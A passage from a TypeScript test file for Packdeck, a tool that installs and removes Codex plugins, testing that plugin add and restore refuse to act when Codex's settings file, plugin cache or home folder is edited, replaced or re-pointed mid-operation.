    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const stateFile = path.join(homes.packdeck, "state.json");
  const rename = fs.renameSync;
  let armed = true;
  // The edit lands as the state that gives up the install is saved, between restore's checks and its removal.
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (!armed || path.resolve(String(to)) !== path.resolve(stateFile)) return;
    const files = Object.values(JSON.parse(fs.readFileSync(stateFile, "utf8")).files ?? {}) as Array<{ codexInstalls?: string[] }>;
    if (files.some((book) => book.codexInstalls?.includes("pd-work@packdeck"))) return;
    armed = false;
    fs.writeFileSync(config, `# mine\n${fs.readFileSync(config, "utf8")}`);
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /config\.toml changed while Packdeck was reading it; Codex's copy of pd-work@packdeck was not removed/);
  assert.deepEqual(sent, []);
  assert.equal(armed, false);
  assert.match(fs.readFileSync(config, "utf8"), /# mine/);
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.match(fs.readFileSync(config, "utf8"), /# mine/);
});

// Whether a call is made on behalf of the named function in src/apply.ts, so a stand-in file system change lands at one
// exact step of a switch or restore.
const calledFrom = (name: string) => (new Error().stack ?? "").includes(name);

// Points the Codex home at another folder holding the same settings bytes; returns how to put it back.
function moveCodexHome(homes: ReturnType<typeof defaultHomes>): () => void {
  const other = path.join(path.dirname(homes.codex), "codex-other");
  const moved = path.join(path.dirname(homes.codex), "codex-moved");
  fs.mkdirSync(other);
  fs.copyFileSync(path.join(homes.codex, "config.toml"), path.join(other, "config.toml"));
  fs.renameSync(homes.codex, moved);
  fs.symlinkSync(other, homes.codex, "junction");
  return () => {
    fs.unlinkSync(homes.codex);
    fs.renameSync(moved, homes.codex);
    fs.rmSync(other, { recursive: true });
  };
}

// The settings file's place is checked last before add, after the settings read and the look at the cache: a settings
// route replaced right after that look, even by a file with the same bytes, gets no install.
test("codex plugin add is not sent once Codex's settings file is reached elsewhere after its last look", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const lstat = fs.lstatSync;
  const read = fs.readFileSync;
  let reads = 0;
  let swapped = false;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (calledFrom("readCodexSettings") && calledFrom("registerCodex")) reads++;
    return read(target, options as never);
  });
  // The route is replaced at the look at the copy that follows the last reading of the settings.
  t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    const stats = lstat(target, options);
    if (!swapped && reads === 2 && path.basename(path.dirname(String(target))) === "pd-work" && calledFrom("registerCodex")) {
      swapped = true;
      moveCodexHome(homes);
    }
    return stats;
  });
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.equal(swapped, true);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Codex's settings file is no longer at")), effects.join("\n"));
});

// Restore checks the settings file's place last before remove, after its last read of the settings and its last look
// at the copy: a settings route replaced then, even by a file with the same bytes, gets no removal, and the install
// stays for a later restore.
test("restore sends no Codex removal once the settings file is reached elsewhere after its last look", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const lstat = fs.lstatSync;
  let looks = 0;
  let putBack: (() => void) | null = null;
  // Restore looks at the version folder once to decide, then once more after its last settings read, just before the
  // removal; the swap lands after that second look.
  const mocked = t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    const stats = lstat(target, options);
    if (!putBack && path.basename(path.dirname(String(target))) === "pd-work" && calledFrom("restoreCodex") && ++looks === 2) putBack = moveCodexHome(homes);
    return stats;
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /config\.toml is no longer at/);
  assert.ok(putBack, "the settings route was replaced");
  assert.deepEqual(sent, []);
  mocked.mock.restore();
  putBack!();
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
});

// An install restore puts off because its copy could not be read keeps its Codex settings by that decision, even when
// the cache reads differently by the time the settings are put back.
test("restore keeps the settings of a Codex install it put off, though the cache then reads as empty", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const readdir = fs.readdirSync;
  const lstat = fs.lstatSync;
  // Restore's own look at the cache cannot list it; the settings step then finds the folder missing.
  const listing = t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
    if (path.resolve(String(target)) === path.resolve(cache) && calledFrom("restoreCodex")) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    return readdir(target, options as never);
  });
  const looking = t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    if (path.resolve(String(target)) === path.resolve(cache) && calledFrom("keptCodexTables")) throw Object.assign(new Error("ENOENT: no such file or directory"), { code: "ENOENT" });
    return lstat(target, options);
  });
  sent.length = 0;
  const notices = engine.restore();
  assert.ok(notices.some((line) => line.startsWith("Codex's copy of pd-work@packdeck could not be checked")), notices.join("\n"));
  assert.deepEqual(sent, []);
  assert.match(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /\[plugins\."pd-work@packdeck"\]/);
  listing.mock.restore();
  looking.mock.restore();
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.doesNotMatch(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /pd-work@packdeck/);
});

// Codex installs from the marketplace its settings name, so add is sent only while Packdeck's marketplace table is as
// the switch wrote it; an edit elsewhere in the settings at the same moment still lets add go.
test("codex plugin add is sent past an unrelated settings edit but not once Packdeck's marketplace source changed", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const config = path.join(homes.codex, "config.toml");
  const read = fs.readFileSync;
  let edit: ((text: string) => string) | null = null;
  // The edit lands just before add reads the settings, after the switch wrote them.
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (edit && calledFrom("readCodexSettings") && calledFrom("registerCodex")) {
      const change = edit;
      edit = null;
      fs.writeFileSync(config, change(read(config, "utf8")));
    }
    return read(target, options as never);
  });
  edit = (text) => `# mine\n${text}`;
  sent.length = 0;
  engine.on("Work");
  assert.equal(edit, null);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), [["plugin", "add", "pd-work@packdeck"]]);
  edit = (text) => text.replace(/^source = .*$/m, 'source = "C:/elsewhere/marketplace"');
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.equal(edit, null);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in")), effects.join("\n"));
});

// The order restore keeps before it sends a Codex removal, as a written spec over the events one restore records: a
// look at the copy, a reading of the settings, a look at the version of the file the settings place holds, a check of
// the settings file's route, each publication of Packdeck's
// record (retired once it no longer lists the install) and the removal sent. Each of the copy, the settings and the
// route may change once, just before any event. A change landing at or before the retired publication must be seen by
// an observation of the same thing after it and before the removal is sent; a change after that thing's last
// observation, and any change while Codex carries out the removal, is outside what Packdeck can see, and the spec
// names those windows by the events they span.
type Watched = "copy" | "settings" | "route";
const watches: Record<string, Watched> = { look: "copy", read: "settings", version: "settings", route: "route" };
function removalOrder(events: string[]): { missed: string[]; unchecked: Record<Watched, string[]> } {
  const retired = events.indexOf("published:retired");
  const send = events.indexOf("send");
  const missed: string[] = [];
  const unchecked: Record<Watched, string[]> = { copy: [], settings: [], route: [] };
  if (retired < 0 || send < retired) missed.push("the removal is sent before the record gives the install up");
  for (const watched of ["copy", "settings"] as const) {
    if (!events.slice(0, Math.max(retired, 0)).some((event) => watches[event] === watched)) missed.push(`the ${watched} decides nothing before the record gives the install up`);
  }
  for (const watched of ["copy", "settings", "route"] as const) {
    for (let at = 0; at <= send; at++) {
      if (events.slice(at, send).some((event) => watches[event] === watched)) continue;
      if (at <= retired) missed.push(`a ${watched} change before ${events[at]} (event ${at}) is not seen`);
      else unchecked[watched].push(events[at]);
    }
  }
  return { missed, unchecked };
}

test("restore's Codex removal order: every change up to the retired publication is seen before the removal is sent", (t) => {
  // change names what is changed at the at-th point: the copy put back as another folder holding the same files, the
  // settings edited in place with a setting of the person's own in the plugin's table, or the settings put back as
  // another file holding the same bytes.
  const run = (change: "copy" | "settings" | "file", at: number) => {
    const events: string[] = [];
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") {
        events.push("send");
        fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
      }
    });
    const config = path.join(homes.codex, "config.toml");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const [version] = fs.readdirSync(cache);
    const { lstatSync, readdirSync, readFileSync, renameSync, writeFileSync } = fs;
    const realpath = fs.realpathSync.native;
    let points = 0;
    let busy = false;
    let changedAt: string | null = null;
    // Repeats of one event in a row are one point, so a change lands once before each distinct step.
    const point = (event: string) => {
      if (busy || sent.length > 0 || !calledFrom("restoreCodex") || events.at(-1) === event) return;
      events.push(event);
      if (points++ !== at) return;
      busy = true;
      changedAt = event;
      if (change === "copy") {
        const aside = path.join(homes.codex, "version-aside");
        renameSync(path.join(cache, version), aside);
        fs.cpSync(aside, path.join(cache, version), { recursive: true });
        fs.rmSync(aside, { recursive: true });
      } else if (change === "settings") {
        writeFileSync(config, readFileSync(config, "utf8").replace('[plugins."pd-work@packdeck"]\n', '[plugins."pd-work@packdeck"]\nnote = "mine"\n'));
      } else {
        const text = readFileSync(config, "utf8");
        renameSync(config, `${config}.aside`);
        writeFileSync(config, text);
        fs.rmSync(`${config}.aside`);
      }
      busy = false;
    };
    const inCache = (target: fs.PathLike) => path.resolve(String(target)).toLowerCase().startsWith(path.resolve(cache).toLowerCase());
    t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
      if (inCache(target)) point("look");
      else if (calledFrom("codexSettingsVersion") && !calledFrom("readCodexSettings")) point("version");
      return lstatSync(target, options);
    });
    t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
      if (inCache(target)) point("look");
      return readdirSync(target, options as never);
    });
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings")) point("read");
      return readFileSync(target, options as never);
    });
    t.mock.method(fs.realpathSync, "native", (target: fs.PathLike, options?: unknown) => {
      if (calledFrom("placeIf")) point("route");
      return realpath(target, options as never);
    });
    // A save of Packdeck's record is observed once published, by the record itself: whether it still lists the install.
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      renameSync(from, to);
      if (path.basename(String(to)) === "state.json") {
        const files = (JSON.parse(readFileSync(to, "utf8")) as { files: Record<string, { codexInstalls?: string[] }> }).files;
        point(Object.values(files).some((book) => book.codexInstalls?.includes("pd-work@packdeck")) ? "published" : "published:retired");
      }
    });
    sent.length = 0;
    let error: unknown = null;
    try {
      engine.restore();
    } catch (caught) {
      error = caught;
    }
    t.mock.restoreAll();
    return { events, sent, error, changedAt, kept: fs.existsSync(path.join(cache, version)), settings: fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "" };
  };
  const clean = run("copy", -1);
  assert.deepEqual(clean.sent, [["plugin", "remove", "pd-work@packdeck"]]);
  const order = removalOrder(clean.events);
  t.diagnostic(`order: ${clean.events.join(" ")}; unchecked copy: ${order.unchecked.copy.join(" ")}; settings: ${order.unchecked.settings.join(" ")}`);
  assert.deepEqual(order.missed, [], clean.events.join(" "));
  // The late windows: the copy is last looked at after the last reading of the settings, so only the look at the
  // settings file's version and route follows it; that version is looked at after every other step but the route
  // check; and the route is checked last of all.
  assert.ok(order.unchecked.copy.length > 0 && order.unchecked.copy.every((event) => event === "version" || event === "route" || event === "send"), order.unchecked.copy.join(" "));
  assert.ok(order.unchecked.settings.every((event) => event === "route" || event === "send"), order.unchecked.settings.join(" "));
  assert.deepEqual(order.unchecked.route, ["send"]);
  // The spec itself fails an order that looks at the copy again only before the record is published.
  const early = [...clean.events];
  const lastLook = early.lastIndexOf("look");
  early.splice(lastLook, 1);
  early.splice(early.indexOf("published:retired"), 0, "look");
  assert.ok(removalOrder(early).missed.some((line) => line.startsWith("a copy change")), early.join(" "));
  // The same order replayed on the real restore: a change before each point up to the last observation of what changed
  // sends nothing and keeps the copy, and the settings keep the person's own edit. The same bytes put back as another
  // file change nothing Codex reads until the last reading; after it they are another file, so nothing is sent.
  const lastRead = clean.events.lastIndexOf("read");
  for (const change of ["copy", "settings", "file"] as const) {
    const last = change === "copy" ? clean.events.lastIndexOf("look") : clean.events.lastIndexOf("version");
    for (let at = change === "file" ? lastRead + 1 : 0; at <= last; at++) {
      const replayed = run(change, at);
      assert.equal(replayed.changedAt, clean.events[at], `${change} changed before ${clean.events[at]} (event ${at}); events ${replayed.events.join(" ")}`);
      assert.deepEqual(replayed.sent, [], `${change} changed before ${clean.events[at]} (event ${at})`);
      assert.equal(replayed.kept, true, `${change} changed before ${clean.events[at]} (event ${at})`);
      if (change === "settings") assert.match(replayed.settings, /note = "mine"/);
    }
  }
});

// Packdeck's marketplace settings are written before add is sent, so settings it cannot read then stop only that
// install with a notice; the switch itself still finishes and is saved.
test("an unreadable Codex settings file at add stops only the install and the switch is still saved", (t) => {
  const sent: string[][] = [];
  const { engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  engine.off("Work");
  const read = fs.readFileSync;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (calledFrom("readCodexSettings") && calledFrom("registerCodex")) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    return read(target, options as never);
  });
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("could not be read")), effects.join("\n"));
  assert.equal(engine.status().profiles.find((profile) => profile.name === "Work")?.on, true);
});

// Add looks at the cache after each reading of Codex's settings, so a copy put in place during the first or the last
// reading is not installed over.
test("codex plugin add is not sent over a copy put in place while its settings are read, the first time or the last", (t) => {
  for (const at of [1, 2]) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    });
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const [version] = fs.readdirSync(cache);
    const read = fs.readFileSync;
    let reads = 0;
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      const text = read(target, options as never);
      if (calledFrom("readCodexSettings") && calledFrom("registerCodex") && ++reads === at) {
        const aside = path.join(homes.codex, "version-aside");
        fs.renameSync(path.join(cache, version), aside);
        fs.cpSync(aside, path.join(cache, version), { recursive: true });
        fs.rmSync(aside, { recursive: true });
      }
      return text;
    });
    sent.length = 0;
    const { effects } = engine.on("Work");
    assert.equal(reads, at, `the copy was replaced during reading ${at}`);
    assert.deepEqual(sent.filter((args) => args[1] === "add"), [], `reading ${at}`);
    assert.ok(effects.some((line) => line.startsWith("Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy")), effects.join("\n"));
    t.mock.restoreAll();
  }
});

// Restore reads the settings that decide the removal and only then looks at the copy again, so a copy replaced during
// that read is not removed.
test("restore sends no Codex removal when the copy is replaced while the settings that decide it are read", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const [version] = fs.readdirSync(cache);
  const read = fs.readFileSync;
  let reads = 0;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    const text = read(target, options as never);
    if (calledFrom("readCodexSettings") && calledFrom("restoreCodex") && ++reads === 1) {
      const aside = path.join(homes.codex, "version-aside");
      fs.renameSync(path.join(cache, version), aside);
      fs.cpSync(aside, path.join(cache, version), { recursive: true });
      fs.rmSync(aside, { recursive: true });
    }
    return text;
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /Codex's copy of pd-work@packdeck changed while Packdeck was checking it; it was not removed/);
  // The last reading follows the one that decides, and the copy is looked at after it.
  assert.equal(reads, 2);
  assert.deepEqual(sent, []);
  assert.ok(fs.existsSync(path.join(cache, version)));
});

// The settings are read again after the first look at the copy: an edit made in place during that look stops add once
// Packdeck's marketplace table no longer names its marketplace, while an edit elsewhere lets add go. After the last
// reading the copy is looked at once more, and the settings place must then still hold the file and version that
// reading read: any change during that look, even an unrelated edit or the same bytes put back as another file, stops
// add and remove.
test("codex settings changed while the copy is checked stop add and remove", (t) => {
  const marketplace = (text: string) => text.replace(/^source = .*$/m, 'source = "C:/elsewhere/marketplace"');
  const unrelated = (text: string) => `# mine\n${text}`;
  const note = (text: string) => text.replace('[plugins."pd-work@packdeck"]\n', '[plugins."pd-work@packdeck"]\nnote = "mine"\n');
  const edits = [
    { step: "add", after: 1, edit: marketplace, replace: false, sent: false },
    { step: "add", after: 1, edit: unrelated, replace: false, sent: true },
    { step: "add", after: 2, edit: unrelated, replace: false, sent: false },
    { step: "add", after: 2, edit: (text: string) => text, replace: true, sent: false },
    { step: "remove", after: 2, edit: note, replace: false, sent: false },
    { step: "remove", after: 2, edit: (text: string) => text, replace: true, sent: false },
  ] as const;
  for (const { step, after, edit, replace, sent: goes } of edits) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const config = path.join(homes.codex, "config.toml");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    if (step === "add") engine.off("Work");
    const { readFileSync, readdirSync } = fs;
    let reads = 0;
    let changed = false;
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller)) reads++;
      return readFileSync(target, options as never);
    });
    // The change lands at the first look at the copy after the given reading of the settings: in place, or as another
    // file put where the settings file was.
    t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
      if (reads === after && !changed && calledFrom(caller) && path.resolve(String(target)).toLowerCase().startsWith(path.resolve(cache).toLowerCase())) {
        changed = true;
        const text = edit(readFileSync(config, "utf8"));
        if (replace) {
          fs.renameSync(config, `${config}.aside`);
          fs.writeFileSync(config, text);
          fs.rmSync(`${config}.aside`);
        } else fs.writeFileSync(config, text);
      }
      return readdirSync(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      const { effects } = engine.on("Work");
      const label = `${replace ? "replaced" : "edited"} after reading ${after}`;
      assert.equal(changed, true, label);
      assert.deepEqual(sent.filter((args) => args[1] === "add"), goes ? [["plugin", "add", "pd-work@packdeck"]] : [], label);
      if (!goes) assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("changed while Packdeck was checking its copy")), effects.join("\n"));
    } else {
      const label = replace ? "replaced" : "edited";
      assert.throws(() => engine.restore(), /config\.toml changed while Packdeck was reading it; Codex's copy of pd-work@packdeck was not removed/, label);
      assert.equal(changed, true, label);
      assert.deepEqual(sent, [], label);
      assert.ok(fs.existsSync(cache), label);
      if (!replace) assert.match(fs.readFileSync(config, "utf8"), /note = "mine"/);
    }
    t.mock.restoreAll();
  }
});

// Codex's settings are read from the file actually opened, which must be the plain file the place held when it was
// looked at: another file put there between that look and the open is refused before anything in it is read.
test("codex settings replaced as they are opened are not read for add or the last check before remove", (t) => {
  for (const step of ["add", "remove"] as const) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const config = path.join(homes.codex, "config.toml");
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    if (step === "add") engine.off("Work");
    const { openSync, readFileSync } = fs;
    let opens = 0;
    let read = false;
    // For add the first opening is the one replaced, for remove the last check's, the second.
    t.mock.method(fs, "openSync", (target: fs.PathLike, flags?: fs.OpenMode, mode?: fs.Mode) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller) && ++opens === (step === "add" ? 1 : 2)) {
        const text = readFileSync(config, "utf8");
        fs.renameSync(config, `${config}.aside`);
        fs.writeFileSync(config, text);
        fs.rmSync(`${config}.aside`);
      }
      return openSync(target, flags, mode);
    });
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller) && opens === (step === "add" ? 1 : 2)) read = true;
      return readFileSync(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      const { effects } = engine.on("Work");
      assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
      assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("could not be read")), effects.join("\n"));
    } else {
      assert.throws(() => engine.restore(), /config\.toml was replaced as Packdeck opened it; nothing was read there/);
      assert.deepEqual(sent, []);
    }
    assert.equal(read, false, `nothing was read from the file put in place before ${step}`);
    t.mock.restoreAll();
  }
});

// Codex's settings are opened only once their place is confirmed: a settings route that leads elsewhere when add or
// restore comes to read it is refused before anything there is read.
test("codex settings reached elsewhere are not opened before add or the last check before remove", (t) => {
  for (const step of ["add", "remove"] as const) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    const read = fs.readFileSync;
    const realpath = fs.realpathSync.native;
    let reads = 0;
    let putBack: (() => void) | null = null;
    // The route is pointed elsewhere as the settings reader begins: for add its first reading, for remove its second.
    const reading = t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller)) reads++;
      return read(target, options as never);
    });
    const resolving = t.mock.method(fs.realpathSync, "native", (target: fs.PathLike, options?: unknown) => {
      if (!putBack && calledFrom("readCodexSettings") && calledFrom(caller) && reads === (step === "add" ? 0 : 1)) putBack = moveCodexHome(homes);
      return realpath(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      engine.on("Work");
      assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
      assert.equal(reads, 0);
    } else {
      assert.throws(() => engine.restore(), /config\.toml is no longer at/);
      assert.deepEqual(sent, []);
      assert.equal(reads, 1);
    }
    assert.ok(putBack, `the settings route was pointed elsewhere before ${step}`);
    reading.mock.restore();
    resolving.mock.restore();
    putBack!();
  }
});

// A Codex install restore puts off keeps its settings by the journal's own record, even when the configured Codex home
// leads elsewhere by the time those settings are put back.
test("restore keeps a put-off Codex install's settings though the Codex home then leads to another folder", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  fs.mkdirSync(first);
  fs.mkdirSync(second);
  fs.symlinkSync(first, homes.codex, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const config = path.join(fs.realpathSync.native(first), "config.toml");
  const readdir = fs.readdirSync;
  let pointed = false;
  // Restore cannot list the copy, so it puts the install off; the Codex home is pointed at another folder right then.
  const listing = t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
    if (path.basename(String(target)) === "pd-work" && calledFrom("restoreCodex")) {
      if (!pointed) {
        pointed = true;
        fs.unlinkSync(homes.codex);
        fs.symlinkSync(second, homes.codex, "junction");
      }
      throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    }
    return readdir(target, options as never);
  });
  sent.length = 0;
  engine.restore();
  assert.equal(pointed, true);
  assert.deepEqual(sent, []);
  assert.match(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /\[plugins\."pd-work@packdeck"\]/);
  listing.mock.restore();
  fs.unlinkSync(homes.codex);
  fs.symlinkSync(first, homes.codex, "junction");
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
});
